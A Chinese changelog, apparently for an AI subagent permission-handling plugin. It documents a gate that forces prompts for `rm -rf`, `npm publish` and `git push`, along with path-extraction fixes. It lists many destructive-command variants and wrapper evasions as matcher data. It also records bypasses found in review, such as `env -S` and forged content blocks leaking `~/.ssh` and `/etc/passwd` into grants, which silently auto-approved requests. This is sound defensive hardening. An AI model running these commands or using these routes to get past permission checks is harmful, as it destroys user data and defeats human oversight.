退化成 L2 逐路径记忆——这就是用户最初报告的「同会话内换个路径就重复弹」。

### 现场证据（宿主终端 stdout 原文，即 `lib/bridges/acp.js` 打印的 toolCall）

（该打印点自本版缺口C 起为 `lib/bridges/acp.js:789` 的
`logRequestPermissionToolCall`；`:480` 是 0.7.8 时的行号，下面这份原文即由它打出。）

```json
{
  "_meta": { "qoder": { "toolName": "Bash" } },
  "content": [ { "content": { "text": "ls -la /Users/arming/.nvm/versions/node/v22.22.2/bin" }, "type": "content" } ],
  "kind": "execute",
  "rawInput": { "command": "ls -la /Users/arming/.nvm/versions/node/v22.22.2/bin", "description": "List files in the nvm node bin directory" },
  "status": "pending",
  "title": "ls -la /Users/arming/.nvm/versions/node/v22.22.2/bin",
  "toolCallId": "call_19e6d181e8be4bfb942073ce"
}
```

同一进程内另两条同形态载荷（`echo`/`grep` 混合命令、`python3` heredoc）也是
`_meta.qoder.toolName="Bash"` + `title=整条命令正文`。**`title` 里是命令正文而非
工具名**，正是 0.7.8 那套「title 当权限类别 slug 用」的假设在 qoder 链路失效的地方。

### Fixed

- **`resolveToolName` 新增 `_meta` 来源**（`lib/permission-state.js`）：解析顺序
  `toolCall.name` → `toolCall.toolName` → **`toolCall._meta[<product>].toolName`** →
  **`toolCall._meta.toolName`**（协议级扁平兜底）→ `toolCall.title`。
  - 新增来源标签 `TOOL_NAME_SOURCE.meta = '_meta(TOOL_NAME_SLUGS)'`，随
    `permission-pending` 的 `toolNameSource` 下发（延续 m-1「来源与取值同源」）。
  - `_meta` 取值必须同时过**三重过滤**，一条都不绕过：
    `UNINFORMATIVE_CATEGORY` 占位集（other/unknown/default/misc）、
    `isPermissionScopeSlug` 拒绝集（`external_directory`/`doom_loop`，G-1）、
    `TOOL_NAME_SLUGS` 白名单。畸形输入（`_meta` 非对象、命名空间值非对象、
    `toolName` 缺失/非字符串/纯空白/数组/数字）一律跳过，不抛异常、不放行。
    命名空间与 `toolName` 只认**自身属性**（`ownValue`），不接受原型链上的同名值。
  - 归一化沿用既有规则：返回值保留原样大小写（`'Bash'`），写入侧/命中侧
    `trim().toLowerCase()` 后落 `${productSlug}:${normalized}` 键（`qoder:bash`），
    **不引入 slugify**。
  - 函数签名加第二参 `product`（`resolveToolName(toolCall, product)`）。产品 slug 的
    取法与唯一调用点一致：`product.trim().toLowerCase()`（与 `addToolGrant`/
    `toolGrantCovers` 的授权键前缀同构），并沿用 `lib/index.js` provider 白名单
    那一条 `-cli` 后缀宽容；库内不另造产品标识。省略 `product` 时只跳过命名空间
    那一跳，其余行为不变。
- **日志文案保真（`lib/index.js:271-279`）**：provider 白名单的
  「权限请求不在白名单，**转交互审批**」/「部分越权…**转交互审批**」改为
  「…**继续走会话期/交互判定**」。该分支从来不 `return`，后面还有工作区默认规则、
  会话期路径/类别、工具名、用户落盘白名单四道可能免弹的关卡；旧文案会在最终自动放行时留下一条
  与事实相反的日志，实测正是它把排障方向带偏成「预检顺序不对」。**纯文案，判据与
  返回值未变。**

### 关于「预检顺序」（诊断修正，未改动代码）

0.7.8 的工具名预检（`lib/index.js:295`，一条独立的
`if (toolName && bindParentSessionId && sessionRules.toolGrantCovers(...)) → return 'allow'`）
**本来就排在交互审批之前**。本版它已**不再是独立的一段**：0.7.9 的「统一模型」把它折进
1.5 的 `evaluateRuleSources`——命中会话档且 `via === 'tools'` 时打同一条归因日志并
`return 'allow'`（`lib/index.js:354-367`），位置照旧在弹窗与 `Promise.race` 之前。
它此前对 qoder 从不生效，原因
不是位置，而是 `resolveToolName` 返回 null ⇒ `toolName` 为空 ⇒ 预检条件短路、
`addToolGrant` 也从未被调用。本版不加任何前移动作，改为新增端到端用例锁定该顺序：
「部分越权」日志确实先打，但同一条请求随后被工具名预检放行、**不发
`permission-pending`、不进 `Promise.race`**（见
`test/permission-handler-wiring.test.js` 的
「allow-session 后 sessionRules 里查得到 qoder:bash；换完全不同命令+混合越权路径 ⇒ 直接放行」）。

### 行为影响（用户明确诉求）

同一主代理会话内，只要授权过一次 qoder 的 `Bash`（点「会话期总是允许」或「总是允许」），
**该会话内所有 qoder bash 请求一律免弹，与路径无关**——包括路径全部落在工作区外、
provider 白名单只覆盖了一半的「部分越权」命令。这正是工具名授权的既有语义，
0.7.8 因为读不到 `_meta` 而对 qoder 完全没生效。

### 行为例外（用户明确选择）：危险命令保留交互询问

上面那条「同会话内所有 qoder bash 免弹」有一个用户裁决的例外。用户在
`~/.qoder/settings.json` 的 `permissions.ask` 里定了三条必须每次都问：
`Bash(rm -rf:*)`、`npm publish`、`git push`（`deny: Bash(sudo:*)` 由 qoder 自己硬拒，
不归本插件管）。若不加处理，0.7.9 的工具名授权会把这三类一起放掉。

- **新增 `lib/dangerous-commands.js`**：`dangerousExecuteMatch(toolCall)` 纯函数判据，
  返回 `{rule, segment, source}` 或 `null`。
  - 生效条件：`toolCall.kind` 属执行类（`execute`/`exec`/`shell`/`bash`/`command`），
    **或**能取到 `rawInput.command`。命令正文取值优先级
    `rawInput.command` → `content[].content.text` → `title`。
    **不**把"只有 content 文本"当生效条件：Write/Edit 的 content 块装的是文件正文/diff，
    里面有 `rm -rf` 是代码而非命令（qoder 的执行类请求必然带 `kind:"execute"`，
    且 `rawInput.command` 与 `content[].text` 同值，不因此漏判）。
  - **分段匹配，不做全串 `includes`**：按 `;` `|` `||` `&` `&&` 与换行切成子命令
    （引号内不切分），**只对每段的命令开头判**。所以 `echo "git push"`、
    `echo npm publish`、`grep "git push" file`、`# rm -rf /tmp`、
    `curl 'a=1&rm -rf'`、`git log --grep push` 都不算危险命令。
  - 覆盖的等价写法：`rm -rf` / `rm -fr` / `rm -r -f` / `rm -f -r` / `rm -Rf` /
    `rm --recursive --force` / `rm --force --recursive` / `rm /x -rf` / `rm -v -rf`
    （**递归与强制必须同时具备**，`rm -r`、`rm -f` 单旗帜不触发）；
    `npm publish` 与 `git push` 允许前置全局选项（`npm --silent publish`、
    `git --no-pager push`，判据是"程序名之后第一个非选项 token"）；
    前导环境变量赋值会被跳过（`FOO=1 rm -rf x` 仍判危险）。
  - 大小写：命令名与子命令动词按**小写副本比对**（macOS APFS 默认大小写不敏感卷上
    `RM -RF x` 真会执行 rm）。只影响比对，不影响被记录/展示的原文。
- **接线位置**（`lib/index.js:246-254`）：门排在**一切规则/放行决定之前**——函数体第
  一句就是 `const danger = dangerousExecuteMatch(toolCall)`，命中即打一条
  `危险命令门命中（rm -rf，命令正文取自 rawInput.command），本次不因任何规则放行
  （provider 白名单/工作区默认/会话期/落盘一律关闭）` 的归因日志，然后：
  - provider 白名单快速路径条件带上 `!danger`（`:262`）；
  - 统一评估的 `ruleSources` 在 danger 命中时**整档不推入**（`:345-350`，
    session/disk/workspace 三档一并关闭），`ruleVerdict` 直接取
    `{allowed:false, uncovered: reqPaths}`（`:351-353`）；
  - 请求继续走原有交互审批 ⇒ **不静默放行、仍弹球**（与沙箱越权被排除时同形状）。
  命中范围因此是「任何免弹通道都不吃」，不只是工具名短路：`rm -rf` 即使目标路径在
  工作区内、即使 `qoder:bash` 已授权、即使落在用户落盘白名单里，也照样每次都问。
  （上一版本本节写过「只关掉工具名短路这一条通道」，与实现不符，已按实现改正。）
- **仍然保留的交互**：用户对危险命令点「会话期总是允许」也**不会**变成免弹——授权照旧
  写入 `toolGrants`（既有语义，不改），但下一次同名危险命令仍被门拦下继续询问
  （`test/permission-handler-wiring.test.js` 的「用户对危险命令点了『会话期总是允许』
  也不会把它变成免弹」与缺口A 的「工具档命中后，危险命令三条例外仍须逐次询问」两条钉住）。
- **不覆盖的间接写法**（与 qoder 自身 `Bash(rm -rf:*)` 前缀语义同等盲区，不做猜测性
  拦截）：`sudo rm -rf`、`command rm -rf`、`env rm -rf`、`bash -c 'rm -rf …'`、
  `sh -c`、`find | xargs rm -rf`、`git -C <dir> push`（全局选项带值把动词挤到第三位）、
  `pnpm publish` / `yarn publish` / `lerna publish`、以及 `git clean -fdx` /
  `git reset --hard` 这类同样具破坏性但不在用户名单里的子命令。清单已同步写入模块头
  注释，并有 `test/dangerous-commands.test.js` 的「已知不覆盖写法」用例钉住——
  将来扩展覆盖时必须同时改两处。
  ⚠️ **第三轮追加裁定已把此清单大幅收窄**：透明包装（`sudo`/`command`/`env`/`xargs`…）、
  `bash -c '…'` 解一层、取值选项（`git -C <dir> push`…）、`pnpm/yarn publish`
  **全部转为覆盖**（与宿主侧 `dsh-agent-dispatch` 的 `DANGEROUS_COMMAND_RULES` 对齐）；
  真正仍然不覆盖的是静态不可判定与名单之外的那几类，见下面「行为例外补充」与模块头注释。

### 行为例外补充（第三轮追加裁定）：名单 3 → 5 条 + 取值选项 + 包装写法（与宿主侧对齐）

用户裁决「这几类命令在**任何档位**都必须走交互询问」在宿主通道（`tool/call`）已生效，
但在 ACP 通道（qoder 等产品子代理）没生效——两侧名单与口径**跨仓不同步**：产品侧只有
3 条、且命令动词判定**不跳过取值选项**（宿主侧注释里那句「需人工保持同步」正是为此）。
本轮按宿主侧同一份口径补齐：

- **名单 3 → 5 条**：新增 `pnpm publish`、`yarn publish`（含 `yarn npm publish`，
  yarn 2+ 的写法）。
- **命令动词判定跳过"取值选项"**：`git -C <dir> push`、`git -c k=v push`、
  `npm --prefix <p> publish`、`npm -C /tmp publish`、`pnpm -C /tmp publish`、
  `pnpm --dir /tmp publish`、`yarn --cwd /tmp publish`（`--opt=value` 是单 token，
  不再吃掉下一个）。
  ⚠️ **查表前必须归一大小写**：宿主侧那两张表存的是 `-C`、`--user` 这类**大小写原样**
  的值，而 token 侧先 `toLowerCase()` ⇒ 不归一就永远匹配不上 `-c`，
  `npm -C /tmp publish` / `pnpm -C /tmp publish` **静默放行**（宿主侧实测踩过，本轮
  两侧一起修）。产品侧把**表与 token 都小写化**后查（`lowerSet`），并有专门用例钉住。
- **透明包装**：`sudo` / `command` / `env` / `nohup` / `nice` / `time` / `timeout` /
  `stdbuf` / `xargs` / `busybox` / `toybox`（含各自选项与数值参数：`sudo -u root rm …`、
  `nice -n 10 rm …`、`timeout 5 rm …`），可叠加；程序名按 **basename** 比对
  （`/bin/rm -rf`、`./rm -rf`、`/usr/bin/env rm -rf`）。
- **解一层 shell 包装**：`sh|bash|zsh|dash|ksh -c '<body>'`（含 `-lc`/`-ec` 组合短选项
  与 `-c'rm -rf x'` 粘连写法）把 body 再喂给同一份规则，**递归上限 2 层**；第 3 层起按
  `shell-nesting`（**可疑**）保守转交互，不做无限展开。shell 的 `-c` 判定**大小写敏感**
  （`-C` 是 noclobber，不是 `-c`）——该归一化**只**适用于"取值选项表"。
- 误伤守卫全绿（新增名单后逐条回归）：`echo "git push"`、`grep "git push" file`、
  `git commit -m "git push"`、`git log --grep push`、`npm run publish`、
  `pnpm run publish`、`yarn run publish`、`rm -r`、`rm -f`、`ls -la`、`echo hi`、
  `# rm -rf`、`bash --norc`，以及 `write`/`edit` 正文里提到这些词（正文不是命令字段）。

### 行为放宽（本轮明示）

以下两条是本轮**相对 0.7.8 的行为放宽**（`lib/index.js` 1.5 档的注释把工作区默认档的放宽
「写在 CHANGELOG 的『行为放宽』一节」，指的就是本节；此前该节缺失，属文档欠账）：

1. **工作区默认档：cwd 子树自动放行，无需任何配置**（`lib/permission-rules.js` 的
   `workspaceRuleOf`，挂在 `lib/index.js` 1.5 档的 `tier: 'workspace'`）。请求路径
   **全部**落在本 child 的工作目录子树内即免弹（对标 DSH `workspace-write` 沙箱语义：
   工作区内可写，工作区外才需要问）。cwd 取不到时本档不生效（退回交互审批）；
   危险命令门命中时本档整档关闭。
2. **`paths` 规则由「精确路径集合」改为「目录子树」**（`lib/permission-rules.js` 的
   `compileRulePath` / `pathMatchesClause`）：旧配置里写**文件**路径会覆盖它的**整个
   目录**；遗留 `allowlist.json` 里的 `/tmp/*` 等价于整棵 `/tmp` 子树（`/tmp`、`/tmp/`、
   `/tmp/*`、`/tmp/**` 四种写法同义，见下面「老 `~/.dsh/.../allowlist.json` 在新语义下
   怎么被解释」）。这条对**既有**规则同样生效：用户此前写的细粒度文件条目，本版会覆盖
   到它的兄弟文件。

第 ③ 条（legacy 出口现在按 cwd 绑定）属**收紧**，见下一节。

### 行为收紧：legacy 出口的会话规则改按 cwd 绑定

`lib/index.js` 的会话规则写入从

```js
sessionRules.add(sid, reqPaths, categoryKey)                    // cwd 缺省 ⇒ null ⇒ 通配
```

改为

```js
sessionRules.add(sid, plan.paths, effectiveCategoryKey, bindCwd, { expand: true })
```

即 legacy 出口（决策载荷**不带** `paths` 的老客户端）写出的会话规则现在带 `bindCwd`。
后果：同一主代理会话下、**换一个 cwd** 的同路径请求**不再被这条规则覆盖**，会**多弹一次**
授权球。这是**刻意的收紧**，与统一模型的「规则按 cwd 作用域」一致（工具名档本轮同样要求
「规则 cwd === 请求 cwd」）；`bindCwd` 取不到（null）时仍是通配，与 0.7.8 逐字节一致。
回归钉：`test/permission-state.test.js`「v0.7.9 复审 M-3：cwd 绑定的会话规则不跨 cwd 生效」。

### 复审修复（B-1 阻断 / M-1 fail-open / M-2 口径不一 / M-5 nit）

- **B-1（阻断）：JSON 下钻不得再吃正文键**（`lib/bridges/acp.js` 的
  `extractStructuredPaths`）。旧实现对**任意**字符串值 `JSON.parse` 后下钻，于是改
  `*.json` 配置时（**被编辑文件的正文本身就是 JSON**）正文里的 `{"dest":"~/.ssh/id_rsa"}`
  被当成**结构化路径**收进 `extractPaths` —— 而它是**唯一**能自动变成规则的路径集合
  ⇒ 会话授权里多出 `~/.ssh`，此后同会话对该目录的请求被静默放行。修法两条：
  ① JSON 下钻只允许**容器键**（`CONTAINER_KEYS = {'arguments'}`，老模型把参数以 JSON
  字符串下发）；② 正文键 `newText`/`oldText`/`new_text`/`old_text`/`new_string`/
  `old_string`/`text`（含 `content[].content.text`）**一律不参与**提取。其余结构化来源
  不变：`content[]` diff 块的 `path`、`rawInput.file_path`/`rawInput.path`、
  `locations[].path`、`kind==='execute'` 时的命令字段。用例：
  `test/extract-paths.test.js` 的「v0.7.9 复审 B-1」整组 + `test/permission-handler-wiring.test.js`
  的端到端（编辑 JSON 配置后**不得**有 `~/.ssh*` 进会话/落盘规则，随后对
  `~/.ssh/known_hosts` 的请求仍须弹窗）。
  ⚠️ **第三轮复审已把这里的"按键名剪枝"升级成递归白名单**（值若是对象/数组，黑名单
  挡不住）——见下面「复审修复（第三轮）」的 Major-1 一条；本条的容器键口径仍然有效。
- **M-1（fail-open）：危险命令门的正文来源补 `arguments.command`**
  （`lib/dangerous-commands.js`，取值实现见新模块 `lib/execute-frame.js`）。旧实现只读
  `rawInput.command` → `content[].content.text` → `title`，于是
  `{name:'shell', arguments:'{"command":"git push --force"}'}` 判 null ⇒ 工具名档短路 ⇒
  门失效（该会话授权过一次 `Bash` 后，`git push`/`rm -rf`/`npm publish` 不再询问）。
  对象与 JSON 字符串两种形状都支持。
- **M-2（口径不一）：执行类判定与命令正文取值单点化**（新文件 `lib/execute-frame.js` 的
  `isExecuteFrame` / `executeCommandText`）。改前危险门的生效条件是「`kind` 属执行类
  **或** 拿得到 `rawInput.command`」，而 `lib/bridges/acp.js` 的路径兜底对 `kind` 明确
  非执行类的帧**一票否决** —— 同一载荷两处相反
  （`{kind:'edit', rawInput:{command:'rm -rf /tmp/x'}}` 在门上命中、在路径层被否）。
  现在两处共用同一份实现，口径统一为「`kind` 明确非执行类 ⇒ 不判危险命令」，`kind`
  缺失时按 `name`/`title` 的执行类 slug 兜底（Claude/Codex 老模型）；`acp.js` 里那句
  「与 `lib/dangerous-commands.js:36` 同一份口径（两处必须一起改）」的注释随之改成对
  单点模块的引用。
  ⚠️ **该"统一口径"已被第三轮复审推翻**：让门跟着 `kind` 一起否决会造成静默放行
  （阻断），现在改为**门与 `kind` 解耦、路径侧仍严格**的**有意不对称** —— 详见下面
  「复审修复（第三轮）」的阻断一条。本条的"单点化"与 `arguments.command` 两条仍然有效。
- **M-5（nit）**：`decisionPaths` 旁挂表在「登记后、消费前进程被打断」时会留下一条
  **不可达**条目（`permId` 单调递增且不复用 ⇒ 永不可能再被读到）——已在 `lib/index.js`
  就地写明前提与边界（未改行为，未扩大改动面）。

### 复审修复（第三轮）：危险命令门与 `kind` 解耦（阻断）+ 结构化提取改递归白名单

第三轮独立只读终审判定「修复后交付」，同时抓到一条阻断与两条 Major。本节记录这轮的
四条改动（**版本仍 0.7.9**，尚未发布）。核心的一句设计裁定先写在前面：

> **门宁可多问，路径宁可少授权。**
> 危险命令门回答的是「**要不要多问一次**」这一个布尔（多问一次是安全方向）；
> 路径提取的产物是**唯一**能自动变成规则的集合（放宽即 fail-open）。
> 两处口径**刻意不同**，谁改哪一侧之前先读 `lib/execute-frame.js` 文件头。

- **🔴 阻断（fail-safe）：危险命令门对「非执行类 kind + 真命令字段」失效 ⇒ 静默放行。**
  现场（终审探针实测）：同一会话先授权 `qoder:bash`（正常 `kind:'execute'` 帧），随后
  `{kind:'other', name:'bash', title:'bash', rawInput:{command:'rm -rf /tmp/build'}}`
  —— 上一版补丁**一条 pending 事件都不发、直接 allow**（补丁前 pristine 会弹窗）。
  根因：上一版把「两处口径统一」当成目标，让门跟着 `kind` 一起对非执行类一票否决
  ⇒ `executeCommandText` 判 null ⇒ 门整档关闭 ⇒ `lib/index.js` 的 `!danger` 分支把
  session/disk/workspace 三档全部推入 ⇒ 命中会话级工具名授权后静默放行。
  改前的老口径是「只要拿得到 `rawInput.command` 就判危险」——这道保守冗余被关掉了。
  现实性：qoder 主链路是 `kind:"execute"` 不受影响，但**仓库自己的 fixture 就把 bash
  帧建模成 `kind:'other'`**（`test/permission-handler-wiring.test.js` 的 `BASH`、
  `BASH_QODER`），且 opencode 的真实载荷从未抓到 ⇒ 无法排除「某产品用非执行类 kind
  发 shell」。
  **修法（第三轮终审裁定，不再自选方向）**：`dangerousExecuteMatch` 与 `kind` **解耦**
  —— 只要请求里存在**命令字段**（`rawInput.command` 或 `arguments.command`，字符串 /
  对象两种形状）就拿它跑危险命令规则。实现落在 `lib/execute-frame.js` 的
  `executeCommandText(toolCall, sources, options)`；`title` / `content[].content.text`
  这两条**文本**来源仍只在执行类帧下可信（否则「写一个叫 `rm -rf.sh` 的文件」会天天弹窗）。
  **路径侧保持严格不变**（`lib/bridges/acp.js` 的 `scanExecuteCommandPaths` 只认执行类
  kind，非执行类一票否决）：这是**有意的不对称**，已写进 `lib/execute-frame.js` 与
  `lib/dangerous-commands.js` 的文件头注释（旧注释被读成「两处必须一致」，正是这次
  出错的诱因）。
  **用户可感知后果（阳性方向）**：非执行类 kind 帧里出现 `rm -rf` / `npm publish` /
  `git push` 时**会多弹一次窗**（此前静默放行）。
- **🟠 Major-1（fail-closed）：结构化提取的黑名单剪枝改成递归白名单**
  （`lib/bridges/acp.js` 的 `extractStructuredPaths`）。旧实现「按键名剪枝」只看
  **键名**、不看**值类型**：值若是对象/数组照常下钻，命中 `PATH_KEYS` 即进产物。终审探针
  的 F 组四条原文：`rawInput.content` 为对象 ⇒ `["/p/a.json","/etc/passwd"]`、
  `arguments.content` 为对象 ⇒ 同样、`rawInput.body` 为对象 ⇒ `["/p/a.json","~/.ssh"]`、
  `rawInput.edits[]` 内层对象 ⇒ `["/p/a.json","/etc/passwd"]`。修法：**只有**
  `rawInput`/`arguments`/`content`/`locations`/`_meta` 这些**结构键**才允许继续下钻
  （外加 `PATH_KEYS` 那一层的取值），其余键一律视为**数据、整棵剪掉**。
  权衡与歧义裁决（注释写在 `descendPathValue` 上，方向 **fail-closed**）：
  「结构键名出现在工具参数里」的形状（`arguments.content` 装正文）按**正文**处理；
  `content[]`/`locations[]` 的**块数组**（块内有 `type`）照旧取块内 `path`（Edit 帧目标
  文件的**主来源**，不许砍）；「路径包在无名对象里」（`content[].content.path`）不再取。
- **🟠 Major-2（文档）：`rawInput` 以 JSON 字符串下发这一形状的用户可感知后果。**
  该形状下 `extractPaths` 归零（`CONTAINER_KEYS` 只含 `arguments`，刻意不含 `rawInput`），
  方向是 fail-closed。后果**必须按三个子形状分别说**（第四轮终审用真实
  `appendUserRule` / `readUserAllowlist` 写临时目录逐形状实测；本节此前把三者混成一条，
  其中形状 **A 写反了**）：

  | 子形状 | 触发条件 | 落盘内容 | `outcome` | 后续**同工具**请求 |
  | --- | --- | --- | --- | --- |
  | **A** | 工具名可解析（`name`/`toolName`/`title` 命中 `TOOL_NAME_SLUGS`）**且**客户端显式下发 `paths: []` | `{paths: [], tools: ["<product>:<toolName>"]}`（`planGrantWrites` 的 `tools` 出口） | `granted-always` | **免弹**（会话级工具档已写）—— 比路径档**更宽**（工具粒度、跨路径） |
  | **B** | 老客户端：**不发 `paths`**（`legacy` 出口；自动分析结果为空 ⇒ `{paths: []}` 被 `appendUserRule` 拒） | 无（落盘失败） | `granted-once-fallback` | **本会话内仍免弹**（`allow-always` 分支照旧写会话级工具档） |
  | **C** | 工具名**解析不出**（不在 `TOOL_NAME_SLUGS`） | 无 | `granted-once-fallback` | 仍弹窗 ⇒ **只有这一形状**才是"点了没用" |

  ⚠️ 形状 A 依赖 **dispatch 侧显式下发 `paths: []`**（1.12.6 起：推测组默认不勾选，
  用户在授权球里清空目录 ⇒ 走 `tools` 出口）；1.12.4 的 `legacy` 出口不带 `paths`，
  对应形状 B。代码依据：`lib/index.js:574-625`（`allow-always` 分支），
  用例：`test/permission-handler-wiring.test.js` 的「allow-always + paths: [] ⇒ 落盘为
  工具档 tools:["qoder:bash"]」（A）、「落盘失败 ⇒ granted-once-fallback」（失败归因）。
  结论：本节原先那句"落盘路径为空 ⇒ 回退成 `granted-once-fallback`（即「总是允许」不持久，
  用户会看到「点了没用」）"**只对形状 C 成立**。保留原口径：**一旦抓到真实载荷就把
  `rawInput` 加进 `CONTAINER_KEYS`**，不要退回"任意字符串都 try `JSON.parse`"。
- **Minor/nit**：① `lib/bridges/acp.js` 数组分支的 `walk(x, depth)` 未递增 depth
  ⇒ `depth > 6` 护栏可被纯数组嵌套绕过，已补 `depth + 1`；② `lib/execute-frame.js` 的
  `own()` 对带 throwing getter 的载荷对象会抛（当前**不可达**：载荷经 JSON-RPC，
  唯一生产调用点在 `lib/index.js:260` 的 try 内、异常收敛为 deny）——已加纯防御 try；
  ③ dispatch 侧的兜底链路见下一条。

- **B-1 的兜底链路（终审 Minor-3，与 dsh-agent-dispatch 版本对齐）**：dispatch 侧
  **1.12.4** 发决策时**不带 `paths`**（`planGrantWrites` 走 `legacy` 出口 ⇒ 只用
  **结构化**路径，推测档/正文里的路径一条都不参与）；**1.12.6** 把推测组设为
  **默认不勾选**（授权球里"推测出来的目录"预填但默认关闭）。两条合起来才是 B-1 的
  完整兜底：即便 `extractPaths` 这一层漏进一条正文假路径，用户那侧的默认值与
  legacy 出口也不会让它自动变成规则。

### 复审修复（第四轮）：正文对象冒充 ACP 块（**阻断**）+ `env -S` 静默放行（Major）

第四轮独立只读终审对上一轮冻结包给出「B-1 真关掉、不对称只朝安全（7 条路径侧阴性全 `[]`）、
误伤 0、跨仓对齐 FAILS=0、篡改变异 4/4 与自报吻合、不变式未放宽」，同时抓到
**1 阻断 + 4 Major + 7 Minor**。本节记录本轮改动（**版本仍 0.7.9**，尚未发布）。

- **🔴 阻断（fail-open）：递归白名单不完整 ⇒ 正文对象冒充 ACP 块 ⇒ 端到端变成会话授权。**
  改前实测（终审探针原文，本仓复现一致）：
  `{kind:'edit', rawInput:{file_path:'/p/a.json', content:{type:'module', path:'/etc/passwd'}}}`
  ⇒ `["/p/a.json","/etc/passwd"]`；`content:[{type:'object', path}]` ⇒ 同样；
  `rawInput:{files:[{content:{path:'/etc/passwd'}}]}` ⇒ 同样（再嵌一层也漏）；
  `_meta:{dest|path}`、`locations:{path}` ⇒ 同样。
  **端到端**（真实 `permissionHandler` 闭包 + 生产 `sessionRules` + `expandPathsWithParents`）：
  `content` 带 `type` 的 Write 帧 ⇒ `extractPaths=["/p/a.json","~/.ssh/id_rsa"]` ⇒ 一次
  `allow-session` 后会话规则含 `/Users/arming/.ssh` ⇒ 此后对 `~/.ssh/known_hosts` 的请求
  `pending=0`、`outcome=allow`（**静默放行**）；对照（正文对象无 `type`）不泄漏。
  根因三条：① `lib/bridges/acp.js` 的 `isContentBlock` 只判 `hasOwnProperty('type')`
  （任何带 `type` 的**正文对象**都被当 ACP 块）；② `descendPathValue` 的 `PATH_KEYS`
  数组分支**完全没有**块形状判定（与 `content[]` 那支口径不一致 ⇒ `files:[{content:{…}}]` 漏）；
  ③ `_meta` 在 `STRUCTURAL_KEYS` 里（只贡献攻击面、无收益）。
  修法三条（`lib/bridges/acp.js`）：
  ① `isContentBlock` 改为 **ACP 块类型白名单**（`ACP_BLOCK_TYPES` =
     text / image / audio / resource_link / resource / diff / content / terminal），
     并抽出**唯一一份**块数组谓词 `contentBlockItems`，`content[]` 那支与 `PATH_KEYS`
     数组分支**共用**它；
  ② **块数组资格只给 toolCall 顶层** 的 `content`/`locations`（`walk(..., atTop)`）：
     `rawInput.content` / `arguments.content` / `rawInput.locations` 这些同名键**一律当正文**
     （既不下钻、也不取值）；块内**不再**下钻同名键（`content[].content` 无论内层带不带
     `type` 都不取 —— 措辞与实现一致，Minor-5）；
  ③ `_meta` 移出 `STRUCTURAL_KEYS`（结构键只剩 `rawInput`/`arguments`）。
  验收：4 组载荷 ⇒ **只含真目标**；E2E 中 `allow-session` 后**会话与落盘**规则都不含任何
  `~/.ssh*`，且随后对 `~/.ssh/known_hosts` 的请求**仍弹窗**（`pending` 增加）。
  转红验证：把 `isContentBlock` 改回 `hasOwnProperty('type')` ⇒ 新增用例转红（含 E2E 一条）。
- **🟠 Major-1（fail-open）：`env -S '<命令>'` / `env --split-string=…` 静默放行。**
  `WRAPPER_VALUE_OPTIONS.env` 登记了 `-S`，但 `-S` 的取值是**整条命令**（多 token），
  通用选项扫描只 `i += 1` 吃掉一个 ⇒ 命令头错位 ⇒ 判 `null` ⇒ 已授权 `qoder:bash` 时
  静默 `allow`。**真机证据**：`env -S "rm -rf /private/tmp/.../envprobe/v1"` 真的把目录
  删掉（exit 0）。修法：新增 `splitStringPayload`，把 `-S`/`--split-string` **之后的全部
  token 拼回**（含 `-S'…'`、`--split-string='…'` 粘连写法），去引号后重新分词、再喂给
  同一份规则。验收：`env -S "rm -rf /x"`、`env --split-string="rm -rf /x"`、
  `env -S'rm -rf /x'` 命中；`env -S "ls /x"`、`env -S "echo rm -rf /x"` 不命中；
  **监听器层**同验（已授权 `qoder:bash` 时三条危险写法各自新增 `pending`）。
  转红验证：把该修法改回原样 ⇒ `env -S` 组用例转红。
- **🟠 Major-2（文档）：删掉「名单与覆盖边界一致」的表述。**
  文件头原称与宿主侧"名单与**覆盖边界**必须一致"；本轮把两侧同一份语料逐条跑了一遍：
  **规则名单**（`RULES` ↔ 宿主 `DANGEROUS_COMMAND_RULES`，5 条 id 与判据语义）确实一致，
  但宿主另有 5 处覆盖、本仓实测 `null`：`coreutils rm -rf x`（宿主把 `coreutils` 当多调用
  二进制）、`find /tmp -exec|-execdir rm -rf {} +`（宿主判 `rm -rf`）、裸解释器读 stdin/脚本
  （`printf '…' | bash`、`bash <<< '…'`、`bash deploy.sh`；宿主按 `SHELL_STDIN_RULE
  ='shell-stdin'` 保守转交互）、`bash -C rm -rf`（宿主判 `rm -rf`；本仓 `shellBody` 对 `-c`
  大小写敏感 ⇒ `null`，**保留分歧不改行为**：本机 `/bin/rm` 是二进制、`bash -C rm` 是
  "执行名为 rm 的脚本"）、自定义执行工具（宿主 `argsTextOf` 拼 args 所有字符串值）。
  现改为「**规则名单一致 + 宿主独有的覆盖逐条列出（附本仓现状）**」，并在
  `test/dangerous-commands.test.js` 把每一条**钉成用例**（含 `bash -c "rm -rf /x"` 仍命中的
  反向断言，防止"放开 `-C`"被误读成"关掉 shell 正文"）。
- **🟠 Major-3（文档）：M-2 段的后果写错 ⇒ 按 A/B/C 逐形状改写**（见上方 M-2 的三行表格）。
  摘要：A（工具名可解析 + 客户端显式下发 `paths: []`）⇒ 落盘
  `{paths: [], tools: ["<product>:<toolName>"]}`、`granted-always`、后续同工具**免弹**
  （**比路径档更宽**）；B（legacy 不发 `paths`）⇒ `granted-once-fallback`，但同会话内仍免弹
  （会话工具档已写）；C（工具名解析不出）⇒ 才是原先描述的"点了没用"。
- **🟠 Major-4（补断言）：把上一轮删掉的正向断言补回。**
  `{title:'execute', rawInput:{command:'rm -rf /tmp/x'}}` ⇒ `rm -rf`（原
  `test/dangerous-commands.test.js:254`），以及终审复现的 `{title:'bash',
  content:[{content:{text:'rm -rf /tmp/x'}}]}` ⇒ `rm -rf`（来源
  `content[].content.text`）—— `kind` 缺失时由 `name`/`title` 的执行类 slug 兜底
  （`lib/execute-frame.js` 的 `isExecuteFrame`）。同时保留"title 不在执行类 slug ⇒
  `content`/`title` 两条文本来源不可信"的阴性对照。
- **Minor（本轮一并处理）**：
  ① **`sudo×9`（包装跳数用尽）静默放行** ⇒ 与宿主对齐：新增
  `WRAPPER_DEPTH_RULE='wrapper-nesting'`（**可疑**、保守转交互），跳数预算导出为
  `MAX_WRAPPER_HOPS=8`；
  ② `locations` 不吃块形状判定 ⇒ 与阻断修法统一口径（单个对象 / 非位置数组 ⇒ 数据）；
  ③ `extractPaths` 遇 throwing getter 会抛 ⇒ 加 `readOwn` + `Object.keys` 防御，与
  `lib/execute-frame.js` 的 `own()` 同口径（抛的那个键跳过，其余键照常收集）；
  ④ `valueOptionsOf` 对 `'__proto__'`/`null` 表会抛 ⇒ 纯防御（own-property + `instanceof Set`
  判定；两条都**不可达**）；
  ⑤ 「诚实降级」措辞比实际宽 ⇒ 按实际行为重写（**无名对象不下钻**；块内同名键一律不下钻）；
